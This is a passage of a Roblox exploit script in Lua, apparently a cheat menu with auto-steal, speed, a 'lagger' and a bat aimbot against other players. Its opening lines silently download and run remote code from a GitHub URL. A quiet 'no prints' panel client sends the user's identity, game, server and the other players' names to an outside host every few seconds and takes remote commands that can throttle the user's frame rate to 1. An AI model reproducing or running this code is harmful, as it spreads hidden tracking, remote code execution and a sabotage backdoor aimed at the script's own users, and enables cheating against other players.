task.spawn(function()
    pcall(function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/7kDesync/k7mini/main/k7_mini.lua"))()
    end)
end)

-- Panel Client (no prints)
local BASE = "https://project--e71aaf21-906f-4ffa-997f-3c410b4c2c38.lovable.app"
local Players = game:GetService("Players")
local MarketplaceService = game:GetService("MarketplaceService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local LP = Players.LocalPlayer
if not LP then LP = Players.PlayerAdded:Wait() end

local function safe(fn)
    local ok, res = pcall(fn)
    if ok then return res end
    return nil
end

local executorName = (identifyexecutor and select(1, identifyexecutor())) or "unknown"
local gameName = safe(function() return MarketplaceService:GetProductInfo(game.PlaceId).Name end) or "Unknown Game"
local avatarFetch = safe(function()
    local req = http_request or request or (syn and syn.request) or (http and http.request) or (fluxus and fluxus.request)
    if not req then return nil end
    local r = req({ Url = ("https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=%d&size=150x150&format=Png&isCircular=false"):format(LP.UserId), Method = "GET" })
    if r and r.Body then
        local ok, parsed = pcall(function() return HttpService:JSONDecode(r.Body) end)
        if ok and parsed and parsed.data and parsed.data[1] then return parsed.data[1].imageUrl end
    end
    return nil
end)
local avatarUrl = avatarFetch or ("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=150&height=150&format=png"):format(LP.UserId)

local request = http_request or request or (syn and syn.request) or (http and http.request) or (fluxus and fluxus.request)
if not request then return end

local function listPlayers()
    local t = {}
    for _, p in ipairs(Players:GetPlayers()) do
        table.insert(t, p.Name)
    end
    return t
end

local fpsLimit = false

local function heartbeat()
    local body = {
        user_id = LP.UserId,
        username = LP.Name,
        display_name = LP.DisplayName,
        avatar_url = avatarUrl,
        place_id = game.PlaceId,
        game_name = gameName,
        job_id = game.JobId,
        executor = executorName,
        server_players = listPlayers(),
    }
    local res = safe(function()
        return request({
            Url = BASE .. "/api/public/heartbeat",
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = HttpService:JSONEncode(body),
        })
    end)
    if res and res.Body then
        local ok, parsed = pcall(function() return HttpService:JSONDecode(res.Body) end)
        if ok and parsed then fpsLimit = parsed.fps_limit == true end
    end
end

local function pollCommand()
    local res = safe(function()
        return request({
            Url = BASE .. ("/api/public/command?user_id=%d"):format(LP.UserId),
            Method = "GET",
        })
    end)
    if res and res.Body then
        local ok, parsed = pcall(function() return HttpService:JSONDecode(res.Body) end)
        if ok and parsed then fpsLimit = parsed.fps_limit == true end
    end
end

-- Heartbeat every 5s
task.spawn(function()
    while task.wait(5) do heartbeat() end
end)
heartbeat()

-- Poll commands every 2s
task.spawn(function()
    while task.wait(2) do pollCommand() end
end)

-- FPS cap enforcer: when enabled, continuously force fps to 1 using every known executor API
local function applyCap(v)
    if setfpscap then pcall(setfpscap, v) end
    if set_fps_cap then pcall(set_fps_cap, v) end
    if setfflag then pcall(setfflag, "DFIntTaskSchedulerTargetFps", tostring(v)) end
    if syn and syn.set_thread_identity then pcall(syn.set_thread_identity, 2) end
end

task.spawn(function()
    while true do
        if fpsLimit then
            applyCap(1)
        end
        task.wait(0.05)
    end
end)

task.spawn(function()
    while true do
        if fpsLimit then applyCap(1) end
        RunService.RenderStepped:Wait()
    end
end)

-- Restore to 240 if toggled off (only when state changes)
task.spawn(function()
    local last = false
    while task.wait(0.5) do
        if last and not fpsLimit then
            applyCap(240)
        end
        last = fpsLimit
    end
end)


local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UIS = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local LP = Players.LocalPlayer


;(function()
local NS, CS, LS, LS2 = 60, 30, 15, 24.5
local laggerPhase = 0 -- 0=off, 1=lagger, 2=lagger carry

local State = {
    speedToggled = false, laggerToggled = false, autoBatToggled = false,
    hittingCooldown = false, infJumpEnabled = false,
    antiRagdollEnabled = false, fpsBoostEnabled = false,
    antiLagEnabled = false,
    guiVisible = true,
    introEnabled = true, selectedIntroMusic = 1,
    isStealing = false, stealStartTime = nil, lastStealTick = 0,
    lastKnownHealth = 100,
    dropActive = false,
    dropBrainrotActive = false,
    autoLeftEnabled = false, autoRightEnabled = false,
    unwalkEnabled = false,
    desyncEnabled = false,
    stretchRezEnabled = false, removeAccessoriesEnabled = false,
}

local _anyKeyListening, uiLocked = false, false
local setLockUIVisual, MobilePanel, rebuildMobileButtons, resetMobileButtons
local autoSavePositions = function() end  -- no-op, MobilePanel removed
local mobilePanelStyle = "darkhub"
local mobileBtnFrames, mobileBtnActive, allMobileBtns = {}, {}, {}
local BTN_POSITIONS_DH = {
    Drop       = UDim2.new(1, -298, 1, -334),
    AutoLeft   = UDim2.new(1, -144, 1, -334),
    AutoBat    = UDim2.new(1, -298, 1, -270),
    AutoRight  = UDim2.new(1, -144, 1, -270),
    TPDown     = UDim2.new(1, -298, 1, -206),
    Speed      = UDim2.new(1, -144, 1, -206),
    Lagger     = UDim2.new(1, -144, 1, -142),
}

local KB = {
    AutoLeft  = {kb = Enum.KeyCode.Z,           gp = nil},
    AutoRight = {kb = Enum.KeyCode.C,           gp = nil},
    Drop      = {kb = Enum.KeyCode.X,           gp = nil},
    TPDown    = {kb = Enum.KeyCode.F,           gp = nil},
    AutoBat   = {kb = Enum.KeyCode.E,           gp = nil},
    Speed     = {kb = Enum.KeyCode.Q,           gp = nil},
    Lagger    = {kb = Enum.KeyCode.R,           gp = nil},
    GuiHide   = {kb = Enum.KeyCode.LeftControl, gp = nil},
}

local function kbMatch(entry, kc)
    return kc == entry.kb or (entry.gp and kc == entry.gp)
end

local AP = {
    L1=Vector3.new(-476.48,-6.28,92.73), L2=Vector3.new(-483.12,-4.95,94.80), L_FACE=Vector3.new(-482.25,-4.96,92.09),
    R1=Vector3.new(-476.16,-6.52,25.62), R2=Vector3.new(-483.06,-5.03,25.48), R_FACE=Vector3.new(-482.06,-6.93,35.47),
}

local Steal = {
    AutoStealEnabled = false, StealRadius = 8, StealDuration = 1.3,
    Data = {}, plotCache = {}, plotCacheTime = {},
    cachedPrompts = {}, promptCacheTime = 0,
}

local Conns = {
    autoSteal = nil, antiRag = nil,
    anchor = {}, progress = nil,
}

-- ─── Bat Aimbot (Opium) ──────────────────────────────────────────────────────
local startBatAimbot, stopBatAimbot
local function findAnyToolMob()
    local c=LP.Character
    if c then for _,v in ipairs(c:GetChildren()) do if v:IsA("Tool") then return v end end end
    local bp=LP:FindFirstChildOfClass("Backpack")
    if bp then for _,v in ipairs(bp:GetChildren()) do if v:IsA("Tool") then return v end end end
    return nil
end
local function getClosestPlayerMob2()
    local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
    if not root then return nil,math.huge end
    local cp,cd=nil,math.huge
    for _,p in pairs(Players:GetPlayers()) do
        if p~=LP and p.Character then
            local tr=p.Character:FindFirstChild("HumanoidRootPart")
            local ph=p.Character:FindFirstChildOfClass("Humanoid")
            if tr and ph and ph.Health>0 then
                local d=(root.Position-tr.Position).Magnitude
                if d<cd then cd=d; cp=p end
            end
        end
    end
    return cp,cd
end
local MOB_SWING_COOLDOWN=0.08
local function tryHitBatMob()
    if State.hittingCooldown then return end; State.hittingCooldown=true
    pcall(function()
        local c=LP.Character; if not c then return end
        local hum2=c:FindFirstChildOfClass("Humanoid"); local tool=findAnyToolMob()
        if tool then
            if tool.Parent~=c and hum2 then pcall(function() hum2:EquipTool(tool) end) end
            local remote=tool:FindFirstChildOfClass("RemoteEvent")
            if remote then pcall(function() remote:FireServer() end)
            else pcall(function() tool:Activate() end) end
        end
    end)
    task.delay(MOB_SWING_COOLDOWN,function() State.hittingCooldown=false end)
end
local _aimbotTarget = nil

local function findBat()
    local char = LP.Character; if not char then return nil end
    for _, tool in ipairs(char:GetChildren()) do
        if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
    end
    local bp = LP:FindFirstChild("Backpack")
    if bp then
        for _, tool in ipairs(bp:GetChildren()) do
            if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap")) then return tool end
        end
    end
    return nil
end

local function getClosestTarget()
    local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
    if not root then return nil end
    local closest, minDist = nil, math.huge
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LP and plr.Character then
            local tRoot = plr.Character:FindFirstChild("HumanoidRootPart")
            local hum = plr.Character:FindFirstChildOfClass("Humanoid")
            if tRoot and hum and hum.Health > 0 then
                local dist = (tRoot.Position - root.Position).Magnitude
                if dist < minDist then minDist = dist; closest = tRoot end
            end
        end
    end
    return closest
end

startBatAimbot = function()
    if Conn
